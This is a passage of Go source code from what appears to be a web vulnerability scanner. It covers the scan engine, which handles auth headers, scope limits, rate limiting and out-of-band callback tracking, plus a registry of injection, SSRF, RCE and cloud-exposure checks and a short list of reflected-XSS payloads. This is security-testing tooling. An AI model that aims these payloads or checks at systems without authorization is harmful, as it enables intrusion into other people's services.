package scanner

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/loudmumble/pry/internal/interactsh"
)

// AuthConfig holds authentication credentials for authenticated scanning.
type AuthConfig struct {
	Headers map[string]string // Static headers (Authorization, Cookie, etc.)
}

// authTransport is a custom http.RoundTripper that injects auth headers
// into every outgoing request.
type authTransport struct {
	base    http.RoundTripper
	headers map[string]string
}

func (t *authTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	for k, v := range t.headers {
		req.Header.Set(k, v)
	}
	return t.base.RoundTrip(req)
}

// ScanProgress reports the current state of a scan in progress.
type ScanProgress struct {
	ChecksTotal     int    `json:"checks_total"`
	ChecksCompleted int    `json:"checks_completed"`
	FindingsCount   int    `json:"findings_count"`
	CurrentCheck    string `json:"current_check"`
	ElapsedMs       int64  `json:"elapsed_ms"`
}

// ProgressCallback is called after each check completes with updated progress.
type ProgressCallback func(progress ScanProgress)

// Check is a single vulnerability check function.
type Check struct {
	Name     string
	Category string
	Run      func(target string, client *http.Client) []Finding
}

// Scanner runs active vulnerability checks against a target URL.
type Scanner struct {
	Checks         []Check
	Concurrency    int
	Timeout        time.Duration
	RateLimit      int // max requests per second; 0 = unlimited
	OOBClient      *interactsh.Client
	CVEDBPath      string // optional: path to local cvedb directory for PoC URL enrichment
	Auth           *AuthConfig
	OnProgress     ProgressCallback // optional progress callback
	ScopePatterns  []string         // URL regex patterns; if set, only in-scope URLs are scanned
	ProxyURL       string           // optional: proxy URL for all scanner traffic
	client         *http.Client
	noFollowClient *http.Client     // pre-built client that returns on first redirect
	oobRegistry    *oobRegistry     // populated per-scan for two-phase OOB collection
	scopeRegexps   []*regexp.Regexp // compiled scope patterns

	// rateTicker gates actual HTTP requests (set in applyRateLimit).
	rateTicker *time.Ticker

	// GraphQL endpoint cache: avoids repeated discovery per target host.
	graphqlOnce     sync.Once
	graphqlEndpoint string

	// Context for cancellation support.
	ctx context.Context

	// Pause/resume support.
	pauseMu sync.Mutex
	pauseCh chan struct{} // closed when NOT paused; created (blocking) when paused
	paused  bool
}

// scopeTransport wraps an http.RoundTripper and silently drops requests to
// URLs outside the configured scope patterns, returning an empty response.
// This is used by SetScopePatterns to enforce target scope across all scanner
// HTTP helpers (doGet, doPost) without modifying each call site.
type scopeTransport struct {
	base     http.RoundTripper
	patterns []*regexp.Regexp
}

func (st *scopeTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	u := req.URL.String()
	for _, re := range st.patterns {
		if re.MatchString(u) {
			return st.base.RoundTrip(req)
		}
	}
	// Out of scope: return an empty 200 response so callers that
	// read the body don't hit nil pointer issues.
	return &http.Response{
		StatusCode: http.StatusOK,
		Body:       io.NopCloser(strings.NewReader("")),
		Header:     make(http.Header),
		Request:    req,
	}, nil
}

// rateLimitedTransport wraps an http.RoundTripper to rate-limit every outgoing
// request by waiting on a ticker channel before each round-trip.
type rateLimitedTransport struct {
	base   http.RoundTripper
	ticker *time.Ticker
}

func (rt *rateLimitedTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	select {
	case <-rt.ticker.C:
		return rt.base.RoundTrip(req)
	case <-req.Context().Done():
		return nil, req.Context().Err()
	}
}

// ApplyRateLimit installs a per-request rate limiter on the scanner's HTTP
// client. Call after setting RateLimit and before Scan. If RateLimit is <= 0
// this is a no-op.
func (s *Scanner) ApplyRateLimit() {
	if s.RateLimit <= 0 {
		return
	}
	if s.rateTicker != nil {
		s.rateTicker.Stop()
	}
	s.rateTicker = time.NewTicker(time.Second / time.Duration(s.RateLimit))
	base := s.client.Transport
	if base == nil {
		base = http.DefaultTransport
	}
	// Avoid double-wrapping if ApplyRateLimit is called more than once.
	if rlt, ok := base.(*rateLimitedTransport); ok {
		base = rlt.base
	}
	s.client.Transport = &rateLimitedTransport{base: base, ticker: s.rateTicker}
}

// SetTLSVerify controls whether the scanner verifies TLS certificates.
// The scanner defaults to InsecureSkipVerify=true; pass true to enforce strict
// verification. Call before SetAuth/ApplyRateLimit so the cast is always clean.
func (s *Scanner) SetTLSVerify(verify bool) {
	unwrapTransport := func(rt http.RoundTripper) *http.Transport {
		for {
			switch v := rt.(type) {
			case *http.Transport:
				return v
			case *rateLimitedTransport:
				rt = v.base
			case *authTransport:
				rt = v.base
			default:
				return nil
			}
		}
	}
	if tr := unwrapTransport(s.client.Transport); tr != nil {
		tr.TLSClientConfig.InsecureSkipVerify = !verify
	}
	// noFollowClient shares the same *http.Transport base, so it is updated too.
}

// SetTransportWrapper wraps the scanner's HTTP transports (e.g. with a
// macro.SessionTransport for automatic session refresh and CSRF rotation).
func (s *Scanner) SetTransportWrapper(wrap func(http.RoundTripper) http.RoundTripper) {
	if wrap == nil {
		return
	}
	for _, c := range []*http.Client{s.client, s.noFollowClient} {
		if c == nil {
			continue
		}
		base := c.Transport
		if base == nil {
			base = http.DefaultTransport
		}
		c.Transport = wrap(base)
	}
}

// SetAuth configures authentication on the scanner by wrapping the HTTP
// transport with an authTransport that injects the configured headers into
// every request. Safe to call before Scan(). If auth is nil this is a no-op.
func (s *Scanner) SetAuth(auth *AuthConfig) {
	if auth == nil || len(auth.Headers) == 0 {
		return
	}
	s.Auth = auth
	wrapWithAuth := func(c *http.Client) {
		base := c.Transport
		if base == nil {
			base = http.DefaultTransport
		}
		// Avoid double-wrapping: unwrap existing authTransport.
		if at, ok := base.(*authTransport); ok {
			base = at.base
		}
		c.Transport = &authTransport{base: base, headers: auth.Headers}
	}
	wrapWithAuth(s.client)
	wrapWithAuth(s.noFollowClient)
}

// SetScopePatterns compiles and sets scope regex patterns. Requests to URLs
// not matching any pattern will be skipped by the scopeTransport installed on
// the scanner's HTTP clients. Pass nil or empty to disable scope enforcement.
func (s *Scanner) SetScopePatterns(patterns []string) {
	s.ScopePatterns = patterns
	s.scopeRegexps = nil
	for _, p := range patterns {
		if re, err := regexp.Compile(p); err == nil {
			s.scopeRegexps = append(s.scopeRegexps, re)
		}
	}
	if len(s.scopeRegexps) == 0 {
		return
	}
	wrapWithScope := func(c *http.Client) {
		base := c.Transport
		if base == nil {
			base = http.DefaultTransport
		}
		// Avoid double-wrapping: unwrap existing scopeTransport.
		if st, ok := base.(*scopeTransport); ok {
			base = st.base
		}
		c.Transport = &scopeTransport{base: base, patterns: s.scopeRegexps}
	}
	wrapWithScope(s.client)
	wrapWithScope(s.noFollowClient)
}

// isInScope returns true if the URL matches at least one scope pattern,
// or if no scope patterns are configured (everything is in scope).
func (s *Scanner) isInScope(targetURL string) bool {
	if len(s.scopeRegexps) == 0 {
		return true
	}
	for _, re := range s.scopeRegexps {
		if re.MatchString(targetURL) {
			return true
		}
	}
	return false
}

// Pause pauses a running scan. Checks that are already in-flight will complete,
// but no new checks will be launched until Resume is called.
func (s *Scanner) Pause() {
	s.pauseMu.Lock()
	defer s.pauseMu.Unlock()
	if s.paused {
		return
	}
	s.paused = true
	s.pauseCh = make(chan struct{})
}

// Resume resumes a paused scan.
func (s *Scanner) Resume() {
	s.pauseMu.Lock()
	defer s.pauseMu.Unlock()
	if !s.paused {
		return
	}
	s.paused = false
	close(s.pauseCh) // unblock all waiters
}

// IsPaused returns whether the scan is currently paused.
func (s *Scanner) IsPaused() bool {
	s.pauseMu.Lock()
	defer s.pauseMu.Unlock()
	return s.paused
}

// SetContext sets a context on the scanner for cancellation support.
func (s *Scanner) SetContext(ctx context.Context) {
	s.ctx = ctx
}

// Close releases resources held by the scanner (e.g. rate-limit ticker).
func (s *Scanner) Close() {
	if s.rateTicker != nil {
		s.rateTicker.Stop()
	}
}

// waitIfPaused blocks until the scanner is unpaused. Returns immediately if not paused.
func (s *Scanner) waitIfPaused() {
	s.pauseMu.Lock()
	if !s.paused || s.pauseCh == nil {
		s.pauseMu.Unlock()
		return
	}
	ch := s.pauseCh
	s.pauseMu.Unlock()
	<-ch // block until Resume closes the channel
}

// oobExpectation records a payload injected by an OOB check and the finding
// to emit if an interaction matching the token arrives.
type oobExpectation struct {
	token   string
	finding Finding
}

// oobRegistry collects OOB expectations from inject-phase checks, then
// resolves them against polled interactions after all checks complete.
type oobRegistry struct {
	mu           sync.Mutex
	expectations []oobExpectation
}

func (r *oobRegistry) Register(token string, finding Finding) {
	r.mu.Lock()
	r.expectations = append(r.expectations, oobExpectation{token: token, finding: finding})
	r.mu.Unlock()
}

func (r *oobRegistry) HasExpectations() bool {
	r.mu.Lock()
	defer r.mu.Unlock()
	return len(r.expectations) > 0
}

func (r *oobRegistry) Resolve(interactions []interactsh.Interaction) []Finding {
	r.mu.Lock()
	defer r.mu.Unlock()

	var findings []Finding
	matched := make(map[int]bool)
	for _, ix := range interactions {
		for i, exp := range r.expectations {
			if matched[i] {
				continue
			}
			if strings.Contains(ix.FullID, exp.token) || strings.Contains(ix.UniqueID, exp.token) {
				f := exp.finding
				f.Evidence = fmt.Sprintf("OOB interaction received: %s from %s", ix.Protocol, ix.RemoteAddress)
				findings = append(findings, f)
				matched[i] = true
				break
			}
		}
	}
	return findings
}

// oobInject generates an OOB payload, registers a finding expectation for it,
// and returns the payload URL/domain. Returns "" if OOB is unavailable.
func (s *Scanner) oobInject(protocol string, finding Finding) string {
	if s.OOBClient == nil || !s.OOBClient.Registered() || s.oobRegistry == nil {
		return ""
	}
	payload := s.OOBClient.GeneratePayload(protocol)
	if payload == "" {
		return ""
	}
	token := extractOOBToken(payload)
	if token == "" {
		return ""
	}
	s.oobRegistry.Register(token, finding)
	return payload
}

// extractOOBToken pulls the random subdomain token from an interactsh payload.
func extractOOBToken(payload string) string {
	s := payload
	for _, prefix := range []string{"http://", "https://", "ldap://", "test@"} {
		s = strings.TrimPrefix(s, prefix)
	}
	if idx := strings.Index(s, "."); idx > 0 {
		return s[:idx]
	}
	return ""
}

// New creates a new scanner with all built-in checks.
func New(concurrency int, timeout time.Duration) *Scanner {
	transport := &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
		MaxIdleConnsPerHost: 20,
		IdleConnTimeout:     90 * time.Second,
	}

	client := &http.Client{
		Timeout:   timeout,
		Transport: transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return fmt.Errorf("too many redirects")
			}
			return nil
		},
	}

	noFollowClient := &http.Client{
		Timeout:   timeout,
		Transport: transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	s := &Scanner{
		Concurrency:    concurrency,
		Timeout:        timeout,
		client:         client,
		noFollowClient: noFollowClient,
	}

	s.registerChecks()
	return s
}

// SetFollowRedirects controls whether the scanner follows HTTP redirects.
// When follow is false, the main client stops on the first redirect (matching
// noFollowClient behaviour). When follow is true, up to maxRedirects hops are
// followed; if maxRedirects is 0 it defaults to 10.
func (s *Scanner) SetFollowRedirects(follow bool, maxRedirects int) {
	if follow {
		if maxRedirects <= 0 {
			maxRedirects = 10
		}
		max := maxRedirects
		s.client.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			if len(via) >= max {
				return fmt.Errorf("too many redirects")
			}
			return nil
		}
	} else {
		s.client.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}
	}
	// noFollowClient always returns on first redirect — never changed.
}

// SetProxy updates the scanner's HTTP clients to use the specified proxy URL.
func (s *Scanner) SetProxy(proxyURL string) {
	s.ProxyURL = proxyURL
	if proxyURL == "" {
		if t, ok := s.client.Transport.(*http.Transport); ok {
			t.Proxy = nil
		}
		if t, ok := s.noFollowClient.Transport.(*http.Transport); ok {
			t.Proxy = nil
		}
		return
	}

	u, err := url.Parse(proxyURL)
	if err != nil {
		return
	}

	if t, ok := s.client.Transport.(*http.Transport); ok {
		t.Proxy = http.ProxyURL(u)
	}
	if t, ok := s.noFollowClient.Transport.(*http.Transport); ok {
		t.Proxy = http.ProxyURL(u)
	}
}

// Scan runs all checks against the target URL and returns findings.
func (s *Scanner) Scan(targetURL string) []Finding {
	return s.runChecks(targetURL, s.CheckNames(), s.Concurrency, s.client)
}

// ScanWithHeaders runs all checks against the target URL using the provided
// headers for authentication. This allows scanning a specific history item
// with its original headers (cookies, auth tokens, etc.) rather than
// constructing fresh unauthenticated requests.
func (s *Scanner) ScanWithHeaders(targetURL string, headers map[string]string) ([]Finding, error) {
	if targetURL == "" {
		return nil, fmt.Errorf("target URL is required")
	}
	if _, err := url.Parse(targetURL); err != nil {
		return nil, fmt.Errorf("invalid target URL: %w", err)
	}

	// Temporarily set auth headers, run the scan, then restore previous state.
	prevAuth := s.Auth
	s.SetAuth(&AuthConfig{Headers: headers})
	findings := s.Scan(targetURL)
	s.Auth = prevAuth

	return findings, nil
}

// runChecks runs the specified checks with given concurrency and client.
func (s *Scanner) runChecks(targetURL string, checkNames []string, concurrency int, client *http.Client) []Finding {
	nameSet := make(map[string]bool)
	for _, n := range checkNames {
		nameSet[strings.ToLower(n)] = true
	}

	// Count total checks that will actually run.
	checksTotal := 0
	for _, c := range s.Checks {
		if nameSet[strings.ToLower(c.Name)] {
			checksTotal++
		}
	}

	// Initialize OOB registry for two-phase blind check collection.
	if s.OOBClient != nil && s.OOBClient.Registered() {
		s.oobRegistry = &oobRegistry{}
	}

	var allFindings []Finding
	var mu sync.Mutex
	sem := make(chan struct{}, concurrency)
	var wg sync.WaitGroup
	checksCompleted := 0
	startTime := time.Now()

	// Per-request rate limiting is handled in rateLimitedTransport.RoundTrip
	// (installed by ApplyRateLimit), so no per-check-launch gating is needed.

	for _, check := range s.Checks {
		if !nameSet[strings.ToLower(check.Name)] {
			continue
		}
		// Bug fix: ScanQueue.Stop() sets status to "stopped" but the scan
		// runs to completion because there's no cancellation path. The ctx
		// field is set by ScanQueue.runJob and cancelled by ScanQueue.Stop()
		// so we can break out of the check loop early.
		if s.ctx != nil {
			select {
			case <-s.ctx.Done():
				break
			default:
			}
			if s.ctx.Err() != nil {
				break
			}
		}
		s.waitIfPaused()
		if s.ctx != nil {
			select {
			case sem <- struct{}{}:
			case <-s.ctx.Done():
				break
			}
			if s.ctx.Err() != nil {
				break
			}
		} else {
			sem <- struct{}{}
		}
		wg.Add(1)
		go func(c Check) {
			defer wg.Done()
			defer func() { <-sem }()
			findings := c.Run(targetURL, client)
			mu.Lock()
			if len(findings) > 0 {
				allFindings = append(allFindings, findings...)
			}
			checksCompleted++
			if s.OnProgress != nil {
				s.OnProgress(ScanProgress{
					ChecksTotal:     checksTotal,
					ChecksCompleted: checksCompleted,
					FindingsCount:   len(allFindings),
					CurrentCheck:    c.Name,
					ElapsedMs:       time.Since(startTime).Milliseconds(),
				})
			}
			mu.Unlock()
		}(check)
	}

	wg.Wait()

	// Phase 2: OOB retry loop — poll at 3s, 7s, 15s cumulative (25s total).
	// Skip if no OOB client registered or no payloads were injected.
	if s.oobRegistry != nil && s.oobRegistry.HasExpectations() &&
		s.OOBClient != nil && s.OOBClient.Registered() {
		elapsed := time.Duration(0)
		for _, cumulative := range []time.Duration{3 * time.Second, 7 * time.Second, 15 * time.Second} {
			wait := cumulative - elapsed
			if wait > 0 {
				if s.ctx != nil {
					timer := time.NewTimer(wait)
					select {
					case <-timer.C:
					case <-s.ctx.Done():
						timer.Stop()
						return allFindings
					}
				} else {
					time.Sleep(wait)
				}
			}
			elapsed = cumulative
			interactions, err := s.OOBClient.Poll()
			if err == nil && len(interactions) > 0 {
				allFindings = append(allFindings, s.oobRegistry.Resolve(interactions)...)
			}
		}
	}
	s.oobRegistry = nil

	// Sort by severity
	sort.Slice(allFindings, func(i, j int) bool {
		return allFindings[i].Severity.Order() < allFindings[j].Severity.Order()
	})

	return allFindings
}

// CheckNames returns the names of all registered checks.
func (s *Scanner) CheckNames() []string {
	names := make([]string, len(s.Checks))
	for i, c := range s.Checks {
		names[i] = c.Name
	}
	return names
}

// UnknownChecks returns the names that match none of the scanner's checks
// (case-insensitive), so callers can reject a typo instead of silently
// running nothing.
func (s *Scanner) UnknownChecks(names []string) []string {
	known := make(map[string]bool, len(s.Checks))
	for _, c := range s.Checks {
		known[strings.ToLower(c.Name)] = true
	}
	var unknown []string
	for _, n := range names {
		if !known[strings.ToLower(n)] {
			unknown = append(unknown, n)
		}
	}
	return unknown
}

// FilterChecks keeps only checks matching the given names.
func (s *Scanner) FilterChecks(names []string) {
	nameSet := make(map[string]bool)
	for _, n := range names {
		nameSet[strings.ToLower(n)] = true
	}
	var filtered []Check
	for _, c := range s.Checks {
		if nameSet[strings.ToLower(c.Name)] {
			filtered = append(filtered, c)
		}
	}
	s.Checks = filtered
}

// FilterCategories keeps only checks whose Category matches one of the given
// category names (case-insensitive).
func (s *Scanner) FilterCategories(categories []string) {
	if len(categories) == 0 {
		return
	}
	catSet := make(map[string]bool, len(categories))
	for _, cat := range categories {
		catSet[strings.ToLower(strings.TrimSpace(cat))] = true
	}
	var filtered []Check
	for _, c := range s.Checks {
		if catSet[strings.ToLower(c.Category)] {
			filtered = append(filtered, c)
		}
	}
	s.Checks = filtered
}

func (s *Scanner) registerChecks() {
	s.Checks = []Check{
		// XSS
		{Name: "xss-reflected", Category: "xss", Run: s.checkReflectedXSS},
		{Name: "xss-dom-sinks", Category: "xss", Run: s.checkDOMXSS},
		{Name: "xss-tag-injection", Category: "xss", Run: s.checkTagInjection},

		// SQL Injection
		{Name: "sqli-error", Category: "sqli", Run: s.checkErrorSQLi},
		{Name: "sqli-boolean", Category: "sqli", Run: s.checkBooleanSQLi},
		{Name: "sqli-time", Category: "sqli", Run: s.checkTimeSQLi},
		{Name: "sqli-union", Category: "sqli", Run: s.checkUnionSQLi},

		// Path Traversal
		{Name: "traversal-linux", Category: "traversal", Run: s.checkLinuxTraversal},
		{Name: "traversal-windows", Category: "traversal", Run: s.checkWindowsTraversal},
		{Name: "traversal-null", Category: "traversal", Run: s.checkNullByteTraversal},

		// Command Injection
		{Name: "cmdi-pipe", Category: "cmdi", Run: s.checkPipeCmdI},
		{Name: "cmdi-semicolon", Category: "cmdi", Run: s.checkSemicolonCmdI},
		{Name: "cmdi-backtick", Category: "cmdi", Run: s.checkBacktickCmdI},

		// Open Redirect
		{Name: "redirect-param", Category: "redirect", Run: s.checkParamRedirect},
		{Name: "redirect-header", Category: "redirect", Run: s.checkHeaderRedirect},

		// SSTI
		{Name: "ssti-jinja", Category: "ssti", Run: s.checkJinjaSSTI},
		{Name: "ssti-freemarker", Category: "ssti", Run: s.checkFreemarkerSSTI},

		// Headers
		{Name: "crlf-injection", Category: "header", Run: s.checkCRLF},

		// CORS
		{Name: "cors-misconfiguration", Category: "cors", Run: s.checkCORS},

		// Info Disclosure
		{Name: "info-disclosure", Category: "info", Run: s.checkInfoDisclosure},

		// SSRF
		{Name: "ssrf", Category: "ssrf", Run: s.checkSSRF},

		// XXE
		{Name: "xxe", Category: "xxe", Run: s.checkXXE},

		// Host Header Injection
		{Name: "host-header-injection", Category: "header", Run: s.checkHostHeaderInjection},

		// Advanced Open Redirect
		{Name: "redirect-advanced", Category: "redirect", Run: s.checkOpenRedirectAdvanced},

		// HTTP Method Override
		{Name: "http-method-override", Category: "authz", Run: s.checkHTTPMethodOverride},

		// Security Misconfiguration
		{Name: "security-misconfig", Category: "misconfig", Run: s.checkSecurityMisconfig},

		// CSRF
		{Name: "csrf-missing", Category: "csrf", Run: s.checkCSRFTokenMissing},

		// Cache Poisoning
		{Name: "cache-poisoning", Category: "cache", Run: s.checkCachePoisoning},

		// JWT
		{Name: "jwt-weakness", Category: "jwt", Run: s.checkJWTWeakness},

		// IDOR
		{Name: "idor", Category: "idor", Run: s.checkIDOR},

		// Rate Limiting
		{Name: "rate-limit-missing", Category: "ratelimit", Run: s.checkRateLimit},

		// GraphQL
		{Name: "graphql-introspection", Category: "graphql", Run: s.checkGraphQLIntrospection},
		{Name: "graphql-batching", Category: "graphql", Run: s.checkGraphQLBatching},
		{Name: "graphql-depth-limit", Category: "graphql", Run: s.checkGraphQLDepthLimit},
		{Name: "graphql-field-suggestions", Category: "graphql", Run: s.checkGraphQLFieldSuggestions},

		// Passive
		{Name: "security-headers", Category: "passive", Run: s.checkSecurityHeaders},

		// OOB Blind
		{Name: "blind-ssrf", Category: "ssrf", Run: s.checkBlindSSRF},
		{Name: "blind-xss", Category: "xss", Run: s.checkBlindXSS},
		{Name: "blind-xxe", Category: "xxe", Run: s.checkBlindXXE},
		{Name: "blind-cmdi", Category: "cmdi", Run: s.checkBlindCmdI},

		// Timing RCE
		{Name: "shellshock", Category: "rce", Run: s.checkShellshock},
		{Name: "el-injection", Category: "rce", Run: s.checkELInjection},
		{Name: "perl-open", Category: "rce", Run: s.checkPerlOpen},
		{Name: "ruby-open", Category: "rce", Run: s.checkRubyOpen},

		// Additional
		{Name: "esi-injection", Category: "injection", Run: s.checkESIInjection},
		{Name: "nosql-injection", Category: "nosqli", Run: s.checkNoSQLi},
		{Name: "log4shell", Category: "rce", Run: s.checkLog4Shell},
		{Name: "deserialization", Category: "rce", Run: s.checkDeserialization},
		{Name: "file-upload", Category: "upload", Run: s.checkFileUpload},
		{Name: "stored-xss-probe", Category: "xss", Run: s.checkStoredXSSProbe},
		{Name: "suspect-transform", Category: "transform", Run: s.checkSuspectTransform},

		// Advanced Scanning
		{Name: "iis-tilde", Category: "info", Run: s.checkIISTilde},
		{Name: "backslash-powered", Category: "injection", Run: s.checkBackslashPowered},
		{Name: "web-cache-deception", Category: "cache", Run: s.checkWebCacheDeception},
		{Name: "php-object-injection", Category: "injection", Run: s.checkPHPObjectInjection},
		{Name: "client-path-traversal", Category: "passive", Run: s.checkClientPathTraversal},
		{Name: "httpoxy", Category: "header", Run: s.checkHTTPoxy},
		{Name: "sri-check", Category: "passive", Run: s.checkSRICheck},
		{Name: "dns-rebinding", Category: "header", Run: s.checkDNSRebinding},
		{Name: "html5-audit", Category: "passive", Run: s.checkHTML5Audit},
		{Name: "sqli-tamper", Category: "sqli", Run: s.checkSQLiTamper},
		{Name: "type-confusion", Category: "injection", Run: s.checkTypeConfusion},
		{Name: "padding-oracle", Category: "injection", Run: s.checkPaddingOracle},

		// Enhanced command execution
		{Name: "cmdi-subshell", Category: "cmdi", Run: s.checkCmdSubshell},
		{Name: "cmdi-windows", Category: "cmdi", Run: s.checkCmdWindows},
		{Name: "cmdi-blind-timing", Category: "cmdi", Run: s.checkCmdInjectionTiming},

		// Header injection
		{Name: "x-original-url-bypass", Category: "header", Run: s.checkXOriginalURL},
		{Name: "xff-bypass", Category: "header", Run: s.checkXForwardedForBypass},
		{Name: "host-header-poisoning", Category: "header", Run: s.checkHostHeaderPoisoning},
		{Name: "referer-injection", Category: "header", Run: s.checkRefererInjection},
		{Name: "via-header-injection", Category: "header", Run: s.checkViaHeaderInjection},
		{Name: "header-reflection", Category: "header", Run: s.checkArbitraryHeaderReflection},

		// Extended checks
		// JWT
		{Name: "jwt-none-alg", Category: "jwt", Run: s.checkJWTNoneAlg},
		{Name: "jwt-rs256-hs256", Category: "jwt", Run: s.checkJWTRS256HS256},
		{Name: "jwt-kid-injection", Category: "jwt", Run: s.checkJWTKIDInjection},

		// OAuth
		{Name: "oauth-csrf", Category: "oauth", Run: s.checkOAuthCSRF},
		{Name: "oauth-redirect-uri", Category: "oauth", Run: s.checkOAuthOpenRedirect},

		// Injection Extended
		{Name: "ldap-injection", Category: "injection", Run: s.checkLDAPInjection},
		{Name: "prototype-pollution", Category: "injection", Run: s.checkPrototypePollution},
		{Name: "mass-assignment", Category: "authz", Run: s.checkMassAssignment},
		{Name: "spring-el-injection", Category: "rce", Run: s.checkSpringELInjection},
		{Name: "nosql-mongodb", Category: "nosqli", Run: s.checkNoSQLMongoDB},

		// SSTI Extended
		{Name: "ssti-twig", Category: "ssti", Run: s.checkSSTITwig},
		{Name: "ssti-velocity", Category: "ssti", Run: s.checkSSTIVelocity},
		{Name: "ssti-handlebars", Category: "ssti", Run: s.checkSSTIHandlebars},

		// File/Info Exposure
		{Name: "git-exposure", Category: "info", Run: s.checkGitExposure},
		{Name: "env-file-exposure", Category: "info", Run: s.checkEnvFileExposure},
		{Name: "backup-file-exposure", Category: "info", Run: s.checkBackupFileExposure},

		// Infrastructure
		{Name: "cloud-metadata-ssrf", Category: "ssrf", Run: s.checkCloudMetadata},
		{Name: "subdomain-takeover", Category: "info", Run: s.checkSubdomainTakeover},
		{Name: "tomcat-path-confusion", Category: "traversal", Run: s.checkTomcatPathConfusion},
		{Name: "nginx-alias-traversal", Category: "traversal", Run: s.checkNginxAliasTraversal},

		// Protocol
		{Name: "smuggling-clte", Category: "smuggling", Run: s.checkHTTPSmugglingCLTE},
		{Name: "websocket-hijack", Category: "cors", Run: s.checkWebSocketHijack},
		{Name: "http-param-pollution", Category: "injection", Run: s.checkHTTPParamPollution},

		// Passive Browser Security
		{Name: "clickjacking", Category: "passive", Run: s.checkClickjacking},
		{Name: "cors-null-origin", Category: "cors", Run: s.checkCORSNullOrigin},
		{Name: "cookie-flags", Category: "passive", Run: s.checkCookieFlags},
		{Name: "hsts-missing", Category: "passive", Run: s.checkHSTSMissing},

		// Advanced Injection
		{Name: "php-lfi-wrapper", Category: "traversal", Run: s.checkPHPLFIWrapper},
		{Name: "xxe-parameter-entity", Category: "xxe", Run: s.checkXXEParameterEntity},
		{Name: "java-deserialization", Category: "rce", Run: s.checkJavaDeserialization},

		// Enumeration / Logic
		{Name: "username-enum-timing", Category: "authz", Run: s.checkUsernameEnumTiming},
		{Name: "business-logic-negative", Category: "logic", Run: s.checkBusinessLogicNegative},

		// XSS Extended
		{Name: "xss-polyglot", Category: "xss", Run: s.checkXSSPolyglot},
		{Name: "html-injection", Category: "xss", Run: s.checkHTMLInjection},

		// Misc
		{Name: "formula-injection", Category: "injection", Run: s.checkFormulaInjection},
		{Name: "s3-bucket-open", Category: "info", Run: s.checkS3BucketOpen},
		{Name: "open-redirect-protocol", Category: "redirect", Run: s.checkOpenRedirectProtocol},
		{Name: "path-traversal-encoded", Category: "traversal", Run: s.checkPathTraversalEncoded},

		// HTTP/2 Desync
		{Name: "h2cl-smuggling", Category: "smuggling", Run: s.checkH2CLSmuggling},
		{Name: "h2te-smuggling", Category: "smuggling", Run: s.checkH2TESmuggling},

		// BFLA
		{Name: "bfla", Category: "authz", Run: s.checkBFLA},

		// Cloud
		{Name: "aws-imds-v1-accessible", Category: "cloud", Run: s.checkAWSIMDSv1},
		{Name: "aws-imds-v2-fallback", Category: "cloud", Run: s.checkAWSIMDSv2Fallback},
		{Name: "azure-metadata-endpoint", Category: "cloud", Run: s.checkAzureMetadata},
		{Name: "gcp-metadata-endpoint", Category: "cloud", Run: s.checkGCPMetadata},
		{Name: "k8s-api-exposed", Category: "cloud", Run: s.checkK8sAPIExposed},
		{Name: "docker-api-exposed", Category: "cloud", Run: s.checkDockerAPIExposed},
		{Name: "firebase-misconfigured", Category: "cloud", Run: s.checkFirebaseMisconfigured},
		{Name: "aws-s3-bucket-public", Category: "cloud", Run: s.checkAWSS3BucketPublic},
		{Name: "azure-storage-public", Category: "cloud", Run: s.checkAzureStoragePublic},
		{Name: "gcp-bucket-public", Category: "cloud", Run: s.checkGCPBucketPublic},
		{Name: "exposed-env-vars", Category: "cloud", Run: s.checkExposedEnvVars},
		{Name: "exposed-debug-endpoints", Category: "cloud", Run: s.checkExposedDebugEndpoints},

		// GraphQL Schema Fuzz
		{Name: "graphql-schema-fuzz", Category: "graphql", Run: s.checkGraphQLSchemaFuzz},
	}
}

// --- XSS Checks ---

// jsURIAttr matches the javascript: payload placed where a browser would run
// it: as the value of an href, src, action or formaction attribute.
var jsURIAttr = regexp.MustCompile(`(?i)\b(?:href|src|action|formaction)\s*=\s*["']?javascript:alert\(1\)`)

// rendersHTML reports whether a browser would render the response as HTML,
// where reflected markup runs. text/plain, JSON and the like do not.
func rendersHTML(resp *http.Response) bool {
	if resp == nil {
		return false
	}
	ct := strings.ToLower(resp.Header.Get("Content-Type"))
	return ct == "" || strings.Contains(ct, "html") || strings.Contains(ct, "xml")
}

// xssReflected reports whether payload came back in a form that executes.
// Markup payloads count when reflected verbatim; a javascript: URI only
// counts inside a URL attribute, since as plain text it is harmless.
func xssReflected(body, payload string) bool {
	if strings.HasPrefix(payload, "javascript:") {
		return jsURIAttr.MatchString(body)
	}
	return strings.Contains(body, payload)
}

func (s *Scanner) checkReflectedXSS(target string, client *http.Client) []Finding {
	xssPayloads := []struct {
		payload string
		desc    string
	}{
		{`<script>alert(1)</script>`, "HTML context script tag"},
		{`"><script>alert(1)</script>`, "attribute breakout script tag"},
		{`'onmouseover='alert(1)'`, "event handler injection"},
		{`javascript:alert(1)`, "href/src javascript URI"},
		// NOTE: {{7*7}} is intentionally NOT here — literal reflection of it is
		// not XSS. Real template injection is handled by the dedicated SSTI
		// checks, which confirm the expression actually evaluates (e.g. to 49).
		{`<img src=x onerror=alert(1)>`, "img tag event handler"},
	}

	// Extract parameters from URL query string; fall back to discoverParams.
	params := extractOrDiscoverParams(s, target, client)

	var findings []Finding

	// Test each parameter with each payload across all content types, and
	// report each parameter once per content type (the first payload that
	// works), not once per payload.
	for _, param := range params {
		reported := map[string]bool{}
		for _, xp := range xssPayloads {
			for _, ir := range injectPayload(target, param, xp.payload) {
				if reported[ir.ContentType] {
					continue
				}
				body, resp, err := doInjectedRequest(client, ir)
				if err == nil && rendersHTML(resp) && xssReflected(body, xp.payload) {
					reported[ir.ContentType] = true
					findings = append(findings, withRaw(resp, body, Finding{
						CheckName:   "xss-reflected",
						Severity:    SeverityMedium,
						URL:         ir.Request.URL.String(),
						Parameter:   ir.Param,
						Payload:     xp.payload,
						Evidence:    truncate(body, 200),
